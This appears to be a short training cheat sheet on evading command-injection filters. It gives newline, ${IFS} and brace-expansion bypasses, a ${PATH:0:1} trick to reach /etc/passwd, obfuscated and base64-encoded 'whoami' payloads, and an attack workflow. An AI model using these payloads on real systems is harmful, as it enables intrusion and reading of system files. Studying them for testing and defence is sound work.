# ================================
# 1. Filter Types
# ================================

- Character Blacklist (; & | space)
- Command Blacklist (whoami, cat)
- WAF (advanced filtering)


# ================================
# 2. Filter Detection
# ================================

127.0.0.1       → works
127.0.0.1;      → blocked (semicolon filtered)
127.0.0.1%0a    → works (newline allowed)

→ Perform step-by-step testing


# ================================
# 3. Operator Bypass
# ================================

; → %0a (newline)


# ================================
# 4. Space Bypass
# ================================

%09       → tab
${IFS}    → space variable
{ls,-la}  → brace expansion


# ================================
# 5. Character Bypass
# ================================

/ → ${PATH:0:1}

Example:
/etc/passwd → ${PATH:0:1}etc${PATH:0:1}passwd


# ================================
# 6. Command Bypass
# ================================

whoami → blocked

Bypass:

w'h'o'am'i
w"h"o"am"i
who$@ami
w\ho\am\i


# ================================
# 7. Advanced Techniques
# ================================

## Case Manipulation
WhOaMi

## Reverse Command
$(rev<<<'imaohw')

## Encoding (Base64)
echo -n 'whoami' | base64

Execution:
bash<<<$(base64 -d<<<ENCODED)


# ================================
# 8. Workflow
# ================================

1. Detect filters
2. Bypass operators
3. Bypass spaces
4. Obfuscate commands
5. Encode payload


# ================================
# 9. Key Takeaways
# ================================

- Filters can be bypassed
- Obfuscation is critical skill
- Encoding is powerful technique
- Always adapt payload to environment
